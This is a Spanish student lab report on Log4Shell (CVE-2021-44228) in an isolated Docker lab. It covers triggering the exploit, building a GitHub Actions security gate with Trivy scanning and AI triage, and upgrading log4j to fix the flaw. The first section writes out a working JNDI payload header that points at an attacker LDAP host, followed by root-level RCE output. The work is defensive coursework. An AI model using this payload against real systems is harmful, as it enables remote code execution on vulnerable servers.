# Informe del laboratorio 

1. Se intalo 

Se uso el entorno para aislar la aplicación y ejecutar los escaneos de seguridad en un entorno controlado 



<!-- Start of picture text -->
: $ docke<br>r compose run --rm trigger -s \<br>-H 'X-Api-Version: ${jndi:ldap://attacker-ldap:1389/Exploit}' \<br>http: //victim:8080/ r<br>[+] run 4/4 4<br>Container 14s-victim<br>Container 14s-ldap E<br>Container 14s-http<br>Container Log4shell-demo-trigger -run-6d92fbd08508<br>ok<br>; sil<br><!-- End of picture text -->

-H 'X-Api-Version: ${jndi:ldap://attacker-ldap:1389/Exploit}' \ http://victim:8080/ [+] run 4/4 ✔️ Container l4s-victim                              Running                0.0s ✔️ Container l4s-ldap                                Running                0.0s ✔️ Container l4s-http                                Running                0.0s ✔️ Container log4shell-demo-trigger-run-6d92fbd08508 Created 0.3s Ok 



<!-- Start of picture text -->
: $ docke<br>ft compose exec victim cat /tmp/pwned.txt<br>=== RCE via Log4Shell (CVE-2021-44228) ===<br>uid=0(root) gid=0(root) groups=0(root) ,@(root) ,1(bin) ,2(daemon) ,3(sys) ,4(adm) ,6(<br>disk) ,10(wheeL) ,11( floppy) ,20(dialout) ,26(tape) ,27(video)<br>d5d8f90207a0<br>Sat Nov 28 20:50:48 UTC 2026<br>S$ I<br>nunca cihicta tin hinarin caln mandacta ina raharara HTTD<br><!-- End of picture text -->

=== RCE via Log4Shell (CVE-2021-44228) === uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11( floppy),20(dialout),26(tape),27(video) d5d8f90207a0 Sat Nov 28 20:50:48 UTC 2026 

2. Se hizo la prueba al repositorio: 

Se modifico el archivo de gate.yml, que se encarga de cambiar la 

configuración según ela configuración ya establecida 

'''     Gate de seguridad del curso. Escanea la app en cada PR, comenta el resultado 

- # con explicacion de IA y BLOQUEA el merge si hay hallazgos. Detecta Log4Shell 

- # (CVE-2021-44228) por la dependencia, sin ejecutar la app. 

- # 

- # Para que la IA comente: guarda un secret del repo con una key GRATIS: 

- #   gh secret set GATE_AI_API_KEY        # p.ej. una key de Groq (gratis) 

- # (opcional) variables para otro proveedor: 

- #   gh variable set GATE_AI_BASE_URL -b 'https://api.groq.com/openai/v1' 

- #   gh variable set GATE_AI_MODEL    -b 'llama-3.3-70b-versatile' 

- # Sin el secret, el gate igual escanea y bloquea; solo se omite la parte de IA. 

on: 

pull_request: 

paths: 

- "seclab/ci-demo-app/**" 

- "seclab/bin/**" 

- ".github/workflows/gate.yml" 

workfl… 

[9:27 p.m., 28/11/2026] Alexa: Gate de seguridad del curso. Escanea la app en cada PR, comenta el resultado 

- # con explicacion de IA y BLOQUEA el merge si hay hallazgos. Detecta Log4Shell 

- # (CVE-2021-44228) por la dependencia, sin ejecutar la app. 

- # 

- # Para que la IA comente: guarda un secret del repo con una key GRATIS: 

- #   gh secret set GATE_AI_API_KEY        # p.ej. una key de Groq (gratis) 

- # (opcional) variables para otro proveedor: 

- #   gh variable set GATE_AI_BASE_URL -b 'https://api.groq.com/openai/v1' 

- #   gh variable set GATE_AI_MODEL    -b 'llama-3.3-70b-versatile' 

- # Sin el secret, el gate igual escanea y bloquea; solo se omite la parte de IA. 

# on: 

pull_request: paths: - "seclab/ci-demo-app/**" - "seclab/bin/**" - ".github/workflows/gate.yml" workflow_dispatch: 

permissions: contents: read pull-requests: write jobs: gate: runs-on: ubuntu-latest env: TARGET: seclab/ci-demo-app steps: - name: Checkout uses: actions/checkout@v4 - name: Escaneo (SCA/SAST/secretos) con Trivy id: scan run: | set +e bash seclab/bin/scan.sh --with-trivy --no-anim "$TARGET" echo "gate_exit=$?" >> "$GITHUB_OUTPUT" REPORT="$(ls -t seclab/.state/*/report.json 2>/dev/null | head -1)" echo "report=$REPORT" >> "$GITHUB_OUTPUT" STATEDIR="$(dirname "$REPORT" 2>/dev/null)" if [ -f "$STATEDIR/scan_error" ]; then echo "scan_error=1" >> "$GITHUB_OUTPUT"; fi - name: Triage con IA -> comment.md if: always() env: GATE_AI_API_KEY: ${{ secrets.GATE_AI_API_KEY }} GATE_AI_BASE_URL: ${{ vars.GATE_AI_BASE_URL }} GATE_AI_MODEL: ${{ vars.GATE_AI_MODEL }} run: | REPORT='${{ steps.scan.outputs.report }}' 

if [ -z "$REPORT" ] || [ ! -f "$REPORT" ]; then printf '<!-- seclab-gate-ai -->\n## 🛡️ Gate de seguridad\n\n⚠️ No se genero reporte (el escaneo no pudo completarse).\n' > comment.md else python3 seclab/bin/ai_triage.py "$REPORT" > comment.md fi echo "----- comment.md -----"; cat comment.md - name: Comentar el PR (crea o actualiza) if: always() && github.event_name == 'pull_request' uses: actions/github-script@v7 with: script: | const fs = require('fs'); const body = fs.readFileSync('comment.md', 'utf8'); const marker = '<!-- seclab-gate-ai -->'; const { owner, repo } = context.repo; const issue_number = context.issue.number; const comments = await github.rest.issues.listComments({ owner, repo, issue_number }); const mine = comments.data.find(c => c.body && c.body.includes(marker)); if (mine) { await github.rest.issues.updateComment({ owner, repo, comment_id: mine.id, body }); } else { await github.rest.issues.createComment({ owner, repo, issue_number, body }); } - name: Avisar al canal (PR bloqueado) if: always() && github.event_name == 'pull_request' && steps.scan.outputs.gate_exit != '0' env: DISCORD_WEBHOOK_URL: ${{ secrets.DISCORD_WEBHOOK_URL }} SLACK_WEBHOOK_URL: ${{ secrets.SLACK_WEBHOOK_URL }} GRAFANA_URL: ${{ vars.GRAFANA_URL }} CHANNEL_URL: ${{ vars.GATE_CHANNEL_URL }} PR_URL: ${{ github.event.pull_request.html_url }} 

PR_NUM: ${{ github.event.pull_request.number }} PR_TITLE: ${{ github.event.pull_request.title }} PR_AUTHOR: ${{ github.event.pull_request.user.login }} RUN_URL: ${{ github.server_url }}/${{ github.repository }}/actions/runs/${{ github.run_id }} REPORT: ${{ steps.scan.outputs.report }} 

run: python3 seclab/bin/notify_pr.py 

- name: Veredicto del gate (fail-closed) if: always() 

run: | if [ "${{ steps.scan.outputs.scan_error }}" = "1" ]; then echo "::error::Escaneo INCOMPLETO — fail-closed."; exit 2 fi GE='${{ steps.scan.outputs.gate_exit }}' if [ "$GE" != "0" ]; then 

echo "::error::Gate bloquea el PR: hay hallazgos de seguridad."; exit 1 fi 

echo "Gate verde: sin hallazgos." 

3. Primera prueba 

Se verifico que al realizar el pull reguest el código hizo la verificación y no permitió que se realizara el pull request, ya que había dependencias comprometidas. 



<!-- Start of picture text -->
@ Summary 5 Annotations<br>All jobs S<br>| © sate fed ween Q. Search iogs @<br>fun details<br>© Usage > @ Setupjob ts<br>B<br>A Worktiowfle > @ Checkout es<br>8 Lockfile > @Escaneo (SCA/SASTI/secretos)con Trivy 225<br>> @ Triagecon 1A-> comment.md 19s<br>> @ Comentar el PR (crea o actualiza) ds<br>> @ Avisar al canal (PR bloqueado) 2s<br>Y © Veredicto<br>del gate (ail<losed) es<br>1» Run if [ ™ = "1" J; then<br>413. Error: sate bloquea et PR: hay hattazgos de seguridad<br>44 Error: Process completed wth exit code 1<br>> @ Post Checkout os<br>> © Completejob 6s<br><!-- End of picture text -->

4. Dependencias comprometidas 

Se encontró que en el archivo pom.yml se encontró que el apache estaba en una versión antigua la 2.14.1, se modifico a la 2.17.0 para que se quitara la dependencia. 

5. Por último, se comprobó que funciona el pull request hace el análisis y lo aprueba 



<!-- Start of picture text -->
@ Lab Log4shell -— Hackwy402 TIRES anNov 21, 9:44 PM UTC ve<br>Securlty Gate (SCA-+18) #11: Pullrequest #14 synchronize by togdshelt Oa<br>Hackwy402<br><!-- End of picture text -->

6. Reflexión 

Implementar controles automáticos es fundamental para proteger el repositorio asegurando la seguridad del código de manera proactiva, además integrar herramientas de análisis continuo permite reparar y comprobar que no haya vulnerabilidades. 

